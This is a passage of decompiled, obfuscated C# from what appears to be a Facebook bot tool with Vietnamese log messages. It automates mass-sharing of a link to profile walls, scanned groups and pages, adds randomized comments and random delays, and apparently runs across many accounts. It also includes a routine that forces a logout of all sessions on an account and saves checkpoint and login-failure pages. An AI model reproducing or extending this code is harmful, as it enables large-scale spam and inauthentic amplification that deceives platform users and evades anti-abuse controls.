					if (a00DA00E_0.method_3())
					{
						return -2;
					}
					int num13;
					do
					{
						a00DA00E_0.method_14("https://m.facebook.com/profile.php");
						num13 = a00DA00E_0.method_122();
					}
					while (num13 == 1);
					if (new List<int> { -3, -2, -1, 2 }.Contains(num13))
					{
						return -1;
					}
					if (a00DA00E_0.D70C0BB0(10, new string[2] { "[data-sigil=\"show_composer\"]", "#timelineBody > div > div > div > div:nth-child(2)" }))
					{
						a00DA00E_0.method_40(2.0);
						if (a00DA00E_0.method_28("[data-sigil=\"touchable aaa_public\"]"))
						{
							a00DA00E_0.F51C9FAA("[data-sigil=\"touchable aaa_public\"]");
						}
						string text4 = a00DA00E_0.D817272A(10.0, new List<string> { "[data-sigil=\"composer-textarea m-textarea-input\"]", "[data-sigil=\"m-textarea-input composer-textarea\"]", "[data-sigil=\"m-textarea-input composer-placeholder-textarea\"]" });
						if (text4 != "")
						{
							if (!a00DA00E_0.method_28("input[value=\"300645083384735\"]"))
							{
								a00DA00E_0.method_40(1.0);
								if (a00DA00E_0.F51C9FAA("#m_composer_privacy_selector #m_privacy_button_text_id"))
								{
									if (a00DA00E_0.method_28("input[value=\"300645083384735\"]", 5.0))
									{
										a00DA00E_0.method_56();
										a00DA00E_0.method_40(1.0);
										a00DA00E_0.FB967934("input[value=\"300645083384735\"]");
										if (!a00DA00E_0.C497E611(3))
										{
											a00DA00E_0.method_16("document.querySelector('#m_composer_set_as_default_privacy_selector').checked=true;");
											a00DA00E_0.method_40(1.0);
											a00DA00E_0.F51C9FAA("#modalDialogView button[type=\"submit\"]");
											a00DA00E_0.method_40(1.0);
										}
									}
									else
									{
										a00DA00E_0.method_16("document.querySelector('[data-sigil=\"dialog-cancel-button\"]').click()");
									}
								}
							}
							a00DA00E_0.D4AB1315(text4, text);
							a00DA00E_0.method_41(3, 5);
							a00DA00E_0.B6806203(text4);
							a00DA00E_0.method_40(2.0);
							if (flag && dictionary_20[F5A72481].Count > 0)
							{
								string f7BF148B = "";
								if (!flag2)
								{
									f7BF148B = dictionary_20[F5A72481].OrderBy((string string_0) => Guid.NewGuid()).FirstOrDefault();
								}
								else
								{
									lock (dictionary_20)
									{
										int index4 = dictionary_20[F5A72481].smethod_6();
										f7BF148B = dictionary_20[F5A72481][index4];
										dictionary_20[F5A72481].RemoveAt(index4);
									}
								}
								a00DA00E_0.D4AB1315(text4, f7BF148B);
								a00DA00E_0.method_40(2.0);
							}
							if (a00DA00E_0.F51C9FAA("#composer-main-view-id > div > div > div:nth-child(3) > div button"))
							{
								a00DA00E_0.method_41(3, 5);
								for (int j = 0; j < 60; j++)
								{
									if (!a00DA00E_0.method_94())
									{
										try
										{
											if (!Convert.ToBoolean(a00DA00E_0.method_16("var x='false'; if(document.querySelector('[data-sigil=\"inprogress\"]')!=null) x=(document.querySelector('[data-sigil=\"inprogress\"]').getAttribute('style')=='')+''; return x")))
											{
												break;
											}
										}
										catch
										{
											break;
										}
										GClass6.smethod_47(1.0);
										continue;
									}
									return -4;
								}
								C6B16219++;
								method_123(C6340311, B09EEA20 + GClass18.EB2AF72C("Đã share tường xong, đợi {time}s..."), GClass6.F5939B1A(num, int_));
							}
						}
					}
				}
				if (flag5)
				{
					num6 = 0;
					if (a00DA00E_0.method_3())
					{
						return -2;
					}
					List<string> source2 = new List<string>();
					if (num4 == 0 || (num4 == 1 && flag6))
					{
						method_123(C6340311, B09EEA20 + GClass18.EB2AF72C("Scan group..."));
						source2 = a00DA00E_0.B79CE921(flag7);
					}
					list2 = ((!flag7) ? source2.Select((string F8BDB392) => F8BDB392).ToList() : source2.Where((string string_0) => string_0.Split('|').Last().ToLower() == "false").ToList());
					if (flag8)
					{
						if (flag7)
						{
							list2.Sort((string string_0, string string_1) => int.Parse(string_1.Split('|')[string_1.Split('|').Length - 2]).CompareTo(int.Parse(string_0.Split('|')[string_0.Split('|').Length - 2])));
						}
						else
						{
							list2.Sort((string string_0, string string_1) => int.Parse(string_1.Split('|').Last()).CompareTo(int.Parse(string_0.Split('|').Last())));
						}
					}
					else
					{
						list2 = list2.OrderBy((string string_0) => Guid.NewGuid()).ToList();
					}
					if (num4 == 1)
					{
						if (flag6)
						{
							source2 = GClass6.FF1E10BB(list2);
							list2 = source2.Where((string B0873094) => list_0.Contains(B0873094.Split('|')[0])).ToList();
						}
						else
						{
							list2 = new List<string>(list_0);
							list2 = list2.OrderBy((string string_0) => Guid.NewGuid()).ToList();
						}
					}
					int num14 = E638E032.random_0.Next(minValue, num3 + 1);
					string text5 = "";
					if (list2.Count > 0)
					{
						method_123(C6340311, B09EEA20 + GClass18.EB2AF72C("Đang share nhóm") + "...");
						int num15 = 0;
						while (num15 < num14)
						{
							while (list2.Count != 0)
							{
								text5 = list2[0];
								list2.Remove(text5);
								text5 = text5.Split('|')[0];
								if (flag9)
								{
									lock (D5A0B91A[F5A72481])
									{
										if (D5A0B91A[F5A72481].Contains(text5))
										{
											continue;
										}
										D5A0B91A[F5A72481].Add(text5);
										goto IL_083f;
									}
								}
								goto IL_083f;
							}
							break;
							IL_083f:
							if (flag10)
							{
								a00DA00E_0.method_14("https://m.facebook.com/groups/" + text5);
								method_73(C6340311, B09EEA20, a00DA00E_0, gclass8_0);
							}
							int num16;
							do
							{
								a00DA00E_0.method_14("https://m.facebook.com/groups/" + text5);
								num16 = a00DA00E_0.method_122();
							}
							while (num16 == 1);
							if (!new List<int> { -3, -2, -1, 2 }.Contains(num16))
							{
								a00DA00E_0.D817272A(10.0, new List<string> { "#MRoot>div>div:nth-child(3) [role=\"button\"]", "[data-sigil=\"show_composer touchable\"]", "#MRoot > div > div> div > div > div:nth-child(2)", "#root > div > div > div > div > div:nth-child(2) > div" });
								if (a00DA00E_0.D70C0BB0(10, new string[4] { "#MRoot>div>div:nth-child(3) [role=\"button\"]", "[data-sigil=\"show_composer touchable\"]", "#MRoot > div > div> div > div > div:nth-child(2)", "#root > div > div > div > div > div:nth-child(2) > div" }))
								{
									a00DA00E_0.method_40(2.0);
									string text6 = a00DA00E_0.D817272A(10.0, new List<string> { "[data-sigil=\"composer-textarea m-textarea-input\"]", "[data-sigil=\"m-textarea-input composer-textarea\"]" });
									if (text6 != "")
									{
										a00DA00E_0.D4AB1315(text6, text);
										a00DA00E_0.method_41(3, 5);
										a00DA00E_0.B6806203(text6);
										a00DA00E_0.method_40(2.0);
										if (flag && dictionary_20[F5A72481].Count > 0)
										{
											string f7BF148B2 = "";
											if (!flag2)
											{
												f7BF148B2 = dictionary_20[F5A72481].OrderBy((string string_0) => Guid.NewGuid()).FirstOrDefault();
											}
											else
											{
												lock (dictionary_20)
												{
													int index5 = dictionary_20[F5A72481].smethod_6();
													f7BF148B2 = dictionary_20[F5A72481][index5];
													dictionary_20[F5A72481].RemoveAt(index5);
												}
											}
											a00DA00E_0.D4AB1315(text6, f7BF148B2);
											a00DA00E_0.method_40(2.0);
										}
										if (a00DA00E_0.F51C9FAA("#composer-main-view-id > div > div > div:nth-child(3) > div button"))
										{
											a00DA00E_0.method_41(3, 5);
											for (int k = 0; k < 60; k++)
											{
												if (!a00DA00E_0.method_94())
												{
													try
													{
														if (!Convert.ToBoolean(a00DA00E_0.method_16("var x='false'; if(document.querySelector('[data-sigil=\"inprogress\"]')!=null) x=(document.querySelector('[data-sigil=\"inprogress\"]').getAttribute('style')=='')+''; return x")))
														{
															break;
														}
													}
													catch
													{
														break;
													}
													GClass6.smethod_47(1.0);
													continue;
												}
												return -4;
											}
											C6B16219++;
											num6++;
											method_123(C6340311, B09EEA20 + string.Format(GClass18.EB2AF72C("Đang share nhóm") + " ({0}/{1})", num6, num14) + ", đợi {time}s...", GClass6.F5939B1A(num, int_));
										}
									}
								}
								num15++;
								continue;
							}
							return -1;
						}
					}
				}
				if (!flag11)
				{
					break;
				}
				num6 = 0;
				if (a00DA00E_0.method_3())
				{
					return -2;
				}
				method_123(C6340311, B09EEA20 + GClass18.EB2AF72C("Scan page..."));
				List<string> list4 = GClass7.F31BCA3B(a00DA00E_0);
				int num17 = E638E032.random_0.Next(minValue2, num5 + 1);
				string text7 = "";
				if (list4.Count <= 0)
				{
					break;
				}
				method_123(C6340311, B09EEA20 + GClass18.EB2AF72C("Đang share page") + "...");
				for (int l = 0; l < num17; l++)
				{
					if (list4.Count == 0)
					{
						break;
					}
					text7 = list4[E638E032.random_0.Next(0, list4.Count)];
					list4.Remove(text7);
					int num18;
					do
					{
						a00DA00E_0.method_14("https://m.facebook.com/" + text7 + "/posts");
						num18 = a00DA00E_0.method_122();
					}
					while (num18 == 1);
					if (!new List<int> { -3, -2, -1, 2 }.Contains(num18))
					{
						if (!a00DA00E_0.D70C0BB0(10, new string[2] { "#rootcontainer>div>div>div>div:nth-child(3)>div>div>div>div>span", "body>div>div>div:nth-child(4)>div>div:nth-child(1)>div>div:nth-child(4)>div>div:nth-child(2)>div:nth-child(1)>div>div>div:nth-child(1)" }))
						{
							continue;
						}
						a00DA00E_0.method_40(2.0);
						string text8 = a00DA00E_0.D817272A(10.0, new List<string> { "[data-sigil=\"composer-textarea m-textarea-input\"]", "[data-sigil=\"m-textarea-input composer-textarea\"]" });
						if (!(text8 != ""))
						{
							continue;
						}
						a00DA00E_0.D4AB1315(text8, text);
						a00DA00E_0.method_41(3, 5);
						a00DA00E_0.B6806203(text8);
						a00DA00E_0.method_40(2.0);
						if (flag && dictionary_20[F5A72481].Count > 0)
						{
							string f7BF148B3 = "";
							if (!flag2)
							{
								f7BF148B3 = dictionary_20[F5A72481].OrderBy((string string_0) => Guid.NewGuid()).FirstOrDefault();
							}
							else
							{
								lock (dictionary_20)
								{
									int index6 = dictionary_20[F5A72481].smethod_6();
									f7BF148B3 = dictionary_20[F5A72481][index6];
									dictionary_20[F5A72481].RemoveAt(index6);
								}
							}
							a00DA00E_0.D4AB1315(text8, f7BF148B3);
							a00DA00E_0.method_40(2.0);
						}
						if (!a00DA00E_0.F51C9FAA("#composer-main-view-id > div > div > div:nth-child(3) > div button"))
						{
							continue;
						}
						a00DA00E_0.method_41(3, 5);
						for (int m = 0; m < 60; m++)
						{
							if (!a00DA00E_0.method_94())
							{
								try
								{
									if (!Convert.ToBoolean(a00DA00E_0.method_16("var x='false'; if(document.querySelector('[data-sigil=\"inprogress\"]')!=null) x=(document.querySelector('[data-sigil=\"inprogress\"]').getAttribute('style')=='')+''; return x")))
									{
										break;
									}
								}
								catch
								{
									break;
								}
								GClass6.smethod_47(1.0);
								continue;
							}
							return -4;
						}
						C6B16219++;
						num6++;
						method_123(C6340311, B09EEA20 + string.Format(GClass18.EB2AF72C("Đang share page") + " ({0}/{1})", num6, num17) + ", đợi {time}s...", GClass6.F5939B1A(num, int_));
						continue;
					}
					return -1;
				}
				break;
			}
			case 1:
			{
				if (flag4)
				{
					method_123(C6340311, B09EEA20 + GClass18.EB2AF72C("Share tường") + "...");
					if (a00DA00E_0.method_3())
					{
						return -2;
					}
					a00DA00E_0.method_14(text);
					a00DA00E_0.method_40(1.0);
					string text9 = "";
					if (flag && dictionary_20[F5A72481].Count > 0)
					{
						if (!flag2)
						{
							text9 = dictionary_20[F5A72481].OrderBy((string string_0) => Guid.NewGuid()).FirstOrDefault();
						}
						else
						{
							lock (dictionary_20)
							{
								int index7 = dictionary_20[F5A72481].smethod_6();
								text9 = dictionary_20[F5A72481][index7];
								dictionary_20[F5A72481].RemoveAt(index7);
							}
						}
						string newValue = a00DA00E_0.method_16("return document.title").ToString();
						text9 = text9.Replace("[u]", newValue);
					}
					method_72(a00DA00E_0, text9);
					if (a00DA00E_0.method_94())
					{
						return -4;
					}
					C6B16219++;
					method_123(C6340311, B09EEA20 + GClass18.EB2AF72C("Đã share tường xong, đợi {time}s..."), GClass6.F5939B1A(num, int_));
				}
				if (flag5)
				{
					List<string> source3 = new List<string>();
					if (num4 == 0 || (num4 == 1 && flag6))
					{
						method_123(C6340311, B09EEA20 + GClass18.EB2AF72C("Scan group..."));
						source3 = a00DA00E_0.B79CE921(flag7);
					}
					list2 = ((!flag7) ? source3.Select((string string_0) => string_0).ToList() : source3.Where((string string_0) => string_0.Split('|').Last().ToLower() == "false").ToList());
					if (flag8)
					{
						if (flag7)
						{
							list2.Sort((string string_0, string string_1) => int.Parse(string_1.Split('|')[string_1.Split('|').Length - 2]).CompareTo(int.Parse(string_0.Split('|')[string_0.Split('|').Length - 2])));
						}
						else
						{
							list2.Sort((string DE05F485, string string_0) => int.Parse(string_0.Split('|').Last()).CompareTo(int.Parse(DE05F485.Split('|').Last())));
						}
					}
					else
					{
						list2 = list2.OrderBy((string string_0) => Guid.NewGuid()).ToList();
					}
					if (num4 == 1)
					{
						if (flag6)
						{
							source3 = GClass6.FF1E10BB(list2);
							list2 = source3.Where((string B485A1AF) => list_0.Contains(B485A1AF.Split('|')[0])).ToList();
						}
						else
						{
							list2 = new List<string>(list_0);
							list2 = list2.OrderBy((string string_0) => Guid.NewGuid()).ToList();
						}
					}
					num6 = 0;
					string text10 = "";
					int num19 = E638E032.random_0.Next(minValue, num3 + 1);
					if (list2.Count > 0)
					{
						method_123(C6340311, B09EEA20 + GClass18.EB2AF72C("Đang share nhóm") + "...");
						int num20 = 0;
						while (num20 < num19)
						{
							while (list2.Count != 0)
							{
								text10 = list2[0];
								list2.Remove(text10);
								text10 = text10.Split('|')[0];
								if (flag9)
								{
									lock (D5A0B91A[F5A72481])
									{
										if (D5A0B91A[F5A72481].Contains(text10))
										{
											continue;
										}
										D5A0B91A[F5A72481].Add(text10);
										goto IL_12cf;
									}
								}
								goto IL_12cf;
							}
							break;
							IL_12cf:
							if (flag10)
							{
								a00DA00E_0.method_14("https://m.facebook.com/groups/" + text10);
								method_73(C6340311, B09EEA20, a00DA00E_0, gclass8_0);
							}
							int num21;
							do
							{
								a00DA00E_0.method_14(text);
								a00DA00E_0.method_40(1.0);
								num21 = a00DA00E_0.method_122();
							}
							while (num21 == 1);
							if (!new List<int> { -3, -2, -1, 2 }.Contains(num21))
							{
								if (a00DA00E_0.method_28("[data-sigil=\"share-popup\"]", 10.0))
								{
									a00DA00E_0.F51C9FAA("[data-sigil=\"share-popup\"]");
									a00DA00E_0.method_40(1.0);
									if (a00DA00E_0.method_28("[data-sigil=\"touchable touchable share-in-a-group-button\"]", 5.0))
									{
										a00DA00E_0.F51C9FAA("[data-sigil=\"touchable touchable share-in-a-group-button\"]");
										a00DA00E_0.method_40(1.0);
										if (a00DA00E_0.method_28("[name=\"group_target\"]", 10.0))
										{
											a00DA00E_0.method_16("document.querySelector('[name=\"group_target\"]').value=\"" + text10 + "\"");
											a00DA00E_0.method_40(1.0);
											if (flag && dictionary_20[F5A72481].Count > 0)
											{
												string f7BF148B4 = "";
												if (!flag2)
												{
													f7BF148B4 = dictionary_20[F5A72481].OrderBy((string string_0) => Guid.NewGuid()).FirstOrDefault();
												}
												else
												{
													lock (dictionary_20)
													{
														int index8 = dictionary_20[F5A72481].smethod_6();
														f7BF148B4 = dictionary_20[F5A72481][index8];
														dictionary_20[F5A72481].RemoveAt(index8);
													}
												}
												a00DA00E_0.D4AB1315("#share_msg_input", f7BF148B4);
												a00DA00E_0.method_40(1.0);
											}
											a00DA00E_0.F51C9FAA("#share_submit");
											a00DA00E_0.method_40(1.0);
										}
									}
								}
								if (!a00DA00E_0.method_94())
								{
									C6B16219++;
									num6++;
									method_123(C6340311, B09EEA20 + string.Format(GClass18.EB2AF72C("Đang share nhóm") + " ({0}/{1})", num6, num19) + ", đợi {time}s...", GClass6.F5939B1A(num, int_));
									num20++;
									continue;
								}
								return -4;
							}
							return -1;
						}
					}
				}
				if (!flag11)
				{
					break;
				}
				num6 = 0;
				if (a00DA00E_0.method_3())
				{
					return -2;
				}
				method_123(C6340311, B09EEA20 + GClass18.EB2AF72C("Scan page..."));
				List<string> list5 = GClass7.F31BCA3B(a00DA00E_0);
				int num22 = E638E032.random_0.Next(minValue2, num5 + 1);
				string text11 = "";
				if (list5.Count <= 0)
				{
					break;
				}
				for (int n = 0; n < num22; n++)
				{
					method_123(C6340311, B09EEA20 + GClass18.EB2AF72C("Đang share page") + "...");
					if (list5.Count == 0)
					{
						break;
					}
					text11 = list5[E638E032.random_0.Next(0, list5.Count)];
					list5.Remove(text11);
					int num23;
					do
					{
						a00DA00E_0.method_14(text);
						a00DA00E_0.method_40(1.0);
						num23 = a00DA00E_0.method_122();
					}
					while (num23 == 1);
					if (!new List<int> { -3, -2, -1, 2 }.Contains(num23))
					{
						if (a00DA00E_0.method_28("[data-sigil=\"share-popup\"]", 10.0))
						{
							a00DA00E_0.F51C9FAA("[data-sigil=\"share-popup\"]");
							a00DA00E_0.method_40(1.0);
							if (a00DA00E_0.method_28("#share-with-message-button", 5.0))
							{
								a00DA00E_0.F51C9FAA("#share-with-message-button");
								a00DA00E_0.method_40(1.0);
								if (a00DA00E_0.method_28("[data-sigil=\"chevron\"]", 5.0))
								{
									a00DA00E_0.F51C9FAA("[data-sigil=\"chevron\"]");
									a00DA00E_0.method_40(1.0);
									if (a00DA00E_0.method_28("#modalDialog > div > div > div > div:nth-child(2) > a:nth-child(4)"))
									{
										a00DA00E_0.F51C9FAA("#modalDialog > div > div > div > div:nth-child(2) > a:nth-child(4)");
										a00DA00E_0.method_40(1.0);
										a00DA00E_0.method_43("[name=\"page_target\"]", text11);
										a00DA00E_0.method_40(1.0);
										if (flag && dictionary_20[F5A72481].Count > 0)
										{
											string f7BF148B5 = "";
											if (!flag2)
											{
												f7BF148B5 = dictionary_20[F5A72481].OrderBy((string string_0) => Guid.NewGuid()).FirstOrDefault();
											}
											else
											{
												lock (dictionary_20)
												{
													int index9 = dictionary_20[F5A72481].smethod_6();
													f7BF148B5 = dictionary_20[F5A72481][index9];
													dictionary_20[F5A72481].RemoveAt(index9);
												}
											}
											a00DA00E_0.D4AB1315("#share_msg_input", f7BF148B5);
											a00DA00E_0.method_40(1.0);
										}
										a00DA00E_0.F51C9FAA("#share_submit");
										a00DA00E_0.method_40(3.0);
									}
								}
							}
						}
						if (!a00DA00E_0.method_94())
						{
							C6B16219++;
							num6++;
							if (num6 < num22)
							{
								method_123(C6340311, B09EEA20 + string.Format(GClass18.EB2AF72C("Đang share page") + " ({0}/{1})", num6, num22) + ", đợi {time}s...", GClass6.F5939B1A(num, int_));
								continue;
							}
							break;
						}
						return -4;
					}
					return -1;
				}
				break;
			}
			case 2:
				a00DA00E_0.method_48();
				a00DA00E_0.B33FF529();
				if (flag4)
				{
					method_123(C6340311, B09EEA20 + GClass18.EB2AF72C("Share tường") + "...");
					if (a00DA00E_0.method_3())
					{
						return -2;
					}
					int num7;
					do
					{
						a00DA00E_0.method_14("https://www.facebook.com/profile.php");
						num7 = a00DA00E_0.method_122();
					}
					while (num7 == 1);
					if (new List<int> { -3, -2, -1, 2 }.Contains(num7))
					{
						return -1;
					}
					string c3090F = "";
					if (flag && dictionary_20[F5A72481].Count > 0)
					{
						if (!flag2)
						{
							c3090F = dictionary_20[F5A72481].OrderBy((string string_0) => Guid.NewGuid()).FirstOrDefault();
						}
						else
						{
							lock (dictionary_20)
							{
								int index = dictionary_20[F5A72481].smethod_6();
								c3090F = dictionary_20[F5A72481][index];
								dictionary_20[F5A72481].RemoveAt(index);
							}
						}
					}
					if (a00DA00E_0.E320DE05(0, text, c3090F))
					{
						C6B16219++;
						method_123(C6340311, B09EEA20 + GClass18.EB2AF72C("Share tường xong, đợi {time}s..."), GClass6.F5939B1A(num, int_));
					}
					if (a00DA00E_0.method_94())
					{
						return -4;
					}
				}
				if (flag5)
				{
					num6 = 0;
					if (a00DA00E_0.method_3())
					{
						return -2;
					}
					List<string> source = new List<string>();
					if (num4 == 0 || (num4 == 1 && flag6))
					{
						method_123(C6340311, B09EEA20 + GClass18.EB2AF72C("Scan group..."));
						source = a00DA00E_0.B79CE921(flag7);
					}
					list2 = ((!flag7) ? source.Select((string B6894988) => B6894988).ToList() : source.Where((string string_0) => string_0.Split('|').Last().ToLower() == "false").ToList());
					if (flag8)
					{
						if (flag7)
						{
							list2.Sort((string DD32CFA3, string A32941BB) => int.Parse(A32941BB.Split('|')[A32941BB.Split('|').Length - 2]).CompareTo(int.Parse(DD32CFA3.Split('|')[DD32CFA3.Split('|').Length - 2])));
						}
						else
						{
							list2.Sort((string string_0, string string_1) => int.Parse(string_1.Split('|').Last()).CompareTo(int.Parse(string_0.Split('|').Last())));
						}
					}
					else
					{
						list2 = list2.OrderBy((string string_0) => Guid.NewGuid()).ToList();
					}
					if (num4 == 1)
					{
						if (flag6)
						{
							source = GClass6.FF1E10BB(list2);
							list2 = source.Where((string D73F233A) => list_0.Contains(D73F233A.Split('|')[0])).ToList();
						}
						else
						{
							list2 = new List<string>(list_0);
							list2 = list2.OrderBy((string string_0) => Guid.NewGuid()).ToList();
						}
					}
					int num8 = E638E032.random_0.Next(minValue, num3 + 1);
					string text2 = "";
					if (list2.Count > 0)
					{
						method_123(C6340311, B09EEA20 + GClass18.EB2AF72C("Đang share nhóm") + "...");
						int num9 = 0;
						while (num9 < num8)
						{
							while (list2.Count != 0)
							{
								text2 = list2[0];
								list2.Remove(text2);
								text2 = text2.Split('|')[0];
								if (flag9)
								{
									lock (D5A0B91A[F5A72481])
									{
										if (D5A0B91A[F5A72481].Contains(text2))
										{
											continue;
										}
										D5A0B91A[F5A72481].Add(text2);
										goto IL_1d6a;
									}
								}
								goto IL_1d6a;
							}
							break;
							IL_1d6a:
							if (flag10)
							{
								a00DA00E_0.method_14("https://m.facebook.com/groups/" + text2);
								method_73(C6340311, B09EEA20, a00DA00E_0, gclass8_0);
							}
							method_123(C6340311, B09EEA20 + string.Format(GClass18.EB2AF72C("Đang share nhóm") + " ({0}/{1})", num6 + 1, num8) + "...");
							int num10;
							do
							{
								a00DA00E_0.method_14("https://www.facebook.com/groups/" + text2);
								num10 = a00DA00E_0.method_122();
							}
							while (num10 == 1);
							if (!new List<int> { -3, -2, -1, 2 }.Contains(num10))
							{
								string c3090F2 = "";
								if (flag && dictionary_20[F5A72481].Count > 0)
								{
									if (!flag2)
									{
										c3090F2 = dictionary_20[F5A72481].OrderBy((string string_0) => Guid.NewGuid()).FirstOrDefault();
									}
									else
									{
										lock (dictionary_20)
										{
											int index2 = dictionary_20[F5A72481].smethod_6();
											c3090F2 = dictionary_20[F5A72481][index2];
											dictionary_20[F5A72481].RemoveAt(index2);
										}
									}
								}
								if (a00DA00E_0.E320DE05(1, text, c3090F2))
								{
									C6B16219++;
									num6++;
									method_123(C6340311, B09EEA20 + string.Format(GClass18.EB2AF72C("Đang share nhóm") + " ({0}/{1})", num6, num8) + ", đợi {time}s...", GClass6.F5939B1A(num, int_));
								}
								if (!a00DA00E_0.method_94())
								{
									num9++;
									continue;
								}
								return -4;
							}
							return -1;
						}
					}
				}
				if (flag11)
				{
					num6 = 0;
					if (a00DA00E_0.method_3())
					{
						return -2;
					}
					method_123(C6340311, B09EEA20 + GClass18.EB2AF72C("Scan page..."));
					List<string> list3 = GClass7.F31BCA3B(a00DA00E_0);
					int num11 = E638E032.random_0.Next(minValue2, num5 + 1);
					string text3 = "";
					if (list3.Count > 0)
					{
						method_123(C6340311, B09EEA20 + GClass18.EB2AF72C("Đang share page") + "...");
						for (int i = 0; i < num11; i++)
						{
							if (list3.Count == 0)
							{
								break;
							}
							text3 = list3[E638E032.random_0.Next(0, list3.Count)];
							list3.Remove(text3);
							method_123(C6340311, B09EEA20 + string.Format(GClass18.EB2AF72C("Đang share page") + " ({0}/{1})", num6 + 1, num11) + "...");
							int num12;
							do
							{
								a00DA00E_0.method_14("https://www.facebook.com/" + text3 + "/posts");
								num12 = a00DA00E_0.method_122();
							}
							while (num12 == 1);
							if (!new List<int> { -3, -2, -1, 2 }.Contains(num12))
							{
								string c3090F3 = "";
								if (flag && dictionary_20[F5A72481].Count > 0)
								{
									if (!flag2)
									{
										c3090F3 = dictionary_20[F5A72481].OrderBy((string A924039A) => Guid.NewGuid()).FirstOrDefault();
									}
									else
									{
										lock (dictionary_20)
										{
											int index3 = dictionary_20[F5A72481].smethod_6();
											c3090F3 = dictionary_20[F5A72481][index3];
											dictionary_20[F5A72481].RemoveAt(index3);
										}
									}
								}
								if (a00DA00E_0.E320DE05(2, text, c3090F3))
								{
									C6B16219++;
									num6++;
									method_123(C6340311, B09EEA20 + string.Format(GClass18.EB2AF72C("Đang share page") + " ({0}/{1})", num6, num11) + ", đợi {time}s...", GClass6.F5939B1A(num, int_));
								}
								if (a00DA00E_0.method_94())
								{
									return -4;
								}
								continue;
							}
							return -1;
						}
					}
				}
				a00DA00E_0.method_49();
				break;
			}
		}
		catch
		{
		}
		return num6;
	}

	public string CC2153BC(string EEB1F13B)
	{
		string text = "";
		if (!EEB1F13B.EndsWith("/"))
		{
			EEB1F13B += "/";
		}
		List<string> list = new List<string>
		{
			"story_fbid=(.*?)&", "permalink/(.*?)/", "v=(.*?)&", "post_id=(.*?)&", "v=(.*?)/", "videos/(.*?)\\?", "videos/(.*?)/", "posts/(.*?)/", "posts/(.*?)\\?", "view_tray_pagination/(.*?)/",
			"fbid=(.*?)&", "multi_permalinks=(.*?)&"
		};
		for (int i = 0; i < list.Count; i++)
		{
			text = Regex.Match(EEB1F13B, list[i].Replace("(.*?)", "\\d+")).Value;
			if (text != "")
			{
				text = text.Replace(list[i].Split(new string[1] { "(.*?)" }, StringSplitOptions.None)[0], "");
				text = text.Replace(list[i].Split(new string[1] { "(.*?)" }, StringSplitOptions.None)[1], "");
				text = text.Replace("?", "");
				if (!text.StartsWith("0"))
				{
					break;
				}
			}
			else
			{
				text = Regex.Match(EEB1F13B, list[i]).Groups[1].Value;
				if (text != "" && !text.Contains("&"))
				{
					break;
				}
			}
		}
		if (text == "" && EEB1F13B.Contains("photos"))
		{
			MatchCollection matchCollection = Regex.Matches(EEB1F13B, "/\\d+/");
			if (matchCollection.Count > 0)
			{
				text = matchCollection[matchCollection.Count - 1].Value;
				text = text.Replace("/", "");
			}
		}
		return text;
	}

	private int method_74(int int_3, string F5AE2389, GClass8 F3092D15, string string_2)
	{
		D6AECB1B(int_3, F5AE2389 + string.Format(GClass18.EB2AF72C("Đang {0}, " + GClass18.EB2AF72C("đợi") + " {{time}}s..."), string_2), F3092D15.method_4("nudDelayFrom"), F3092D15.method_4("nudDelayTo"));
		return 1;
	}

	private void method_75(A00DA00E a00DA00E_0, string string_2, int int_3)
	{
		try
		{
			if (a00DA00E_0 != null)
			{
				string text = GClass23.smethod_0() + "\\log_capture";
				switch (int_3)
				{
				case 0:
					text += "\\checkpoint";
					break;
				case 1:
					text += "\\loginfail";
					break;
				case 2:
					text += "\\disconnect";
					break;
				}
				GClass6.smethod_28(text);
				a00DA00E_0.method_33(text, string_2);
				File.WriteAllText(text + "\\" + string_2 + ".txt", a00DA00E_0.method_13());
				File.WriteAllText(text + "\\" + string_2 + ".html", a00DA00E_0.method_5());
			}
		}
		catch
		{
		}
	}

	private void E6BAAFB3(A00DA00E a00DA00E_0)
	{
		try
		{
			if (!a00DA00E_0.method_79())
			{
				a00DA00E_0.DD9DBF20(bool_9: false, bool_10: true);
			}
		}
		catch
		{
		}
	}

	private bool method_76(A00DA00E a00DA00E_0)
	{
		bool result = false;
		try
		{
			a00DA00E_0.method_14("https://m.facebook.com/settings/security_login/sessions/log_out_all/confirm/");
			a00DA00E_0.method_40(1.0);
			string text = "";
			for (int i = 0; i < 10; i++)
			{
				text = a00DA00E_0.method_16("return document.documentElement.innerHTML.match(new RegExp('/security/settings/sessions/log_out_all/(.*?)\"'))[0].replace('\"','').split('amp;').join('');").ToString();
				if (!(text != ""))
				{
					a00DA00E_0.method_40(1.0);
					continue;
				}
				a00DA00E_0.method_14("https://m.facebook.com" + text);
				result = true;
				return result;
			}
			return result;
		}
		catch
		{
			return result;
		}
	}

	public int method_77(int int_3, string string_2, A00DA00E a00DA00E_0, string string_3, int A8329CB5, int int_4, int BA30FE27, int int_5, int int_6, bool bool_6, int int_7, bool DB88C0B3, List<string> list_5, List<string> CA3FF68B, bool bool_7, List<string> E98EB4BA, string DDAF4B25, int int_8, string CF276D91 = "")
	{
		int num = 0;
		int num2 = a00DA00E_0.D9AD2D17(A8329CB5, int_4);
		string text = "";
		List<string> list = new List<string>();
		bool flag = false;
		try
		{
			list = BEAE608D(a00DA00E_0, int_6, bool_6, int_7, DB88C0B3, list_5, bool_7, E98EB4BA);
			if (CA3FF68B.Count > 0)
			{
				list = list.Except(CA3FF68B).ToList();
			}
			if (list.Count != 0)
			{
				int num3 = 0;
				if (list.Count < num2)
				{
					num2 = list.Count;
				}
				while (list.Count > 0)
				{
					method_123(int_3, string_2 + GClass18.EB2AF72C("Đang") + $" {CF276D91} ({num + 1}/{num2})...");
					text = list[E638E032.random_0.Next(0, list.Count)];
					list.Remove(text);
					string text2 = "";
					while (true)
					{
						if (!flag)
						{
							text2 = a00DA00E_0.method_46("https://mobile.facebook.com/groups/" + text + "/?notif_t=added_to_group_reminder");
						}
						else
						{
							a00DA00E_0.method_14("https://facebook.com/" + text);
							int num4 = a00DA00E_0.method_122();
							if (num4 == 1)
							{
								continue;
							}
							if (new List<int> { -3, -2, -1, 2 }.Contains(num4))
							{
								break;
							}
						}
						int num5 = a00DA00E_0.C3250D05();
						if (num5 == 1)
						{
							if (!flag)
							{
								flag = true;
								a00DA00E_0.method_48();
								a00DA00E_0.B33FF529();
								continue;
							}
							a00DA00E_0.method_54();
						}
						bool flag2 = false;
						if (num5 != 1)
						{
							if (!text2.Contains("invite_response=accept"))
							{
								a00DA00E_0.method_14("https://mobile.facebook.com/groups/" + text + "?view=info");
								a00DA00E_0.method_40(2.0);
								int num6 = a00DA00E_0.method_122();
								if (num6 == 1)
								{
									continue;
								}
								if (new List<int> { -3, -2, -1, 2 }.Contains(num6))
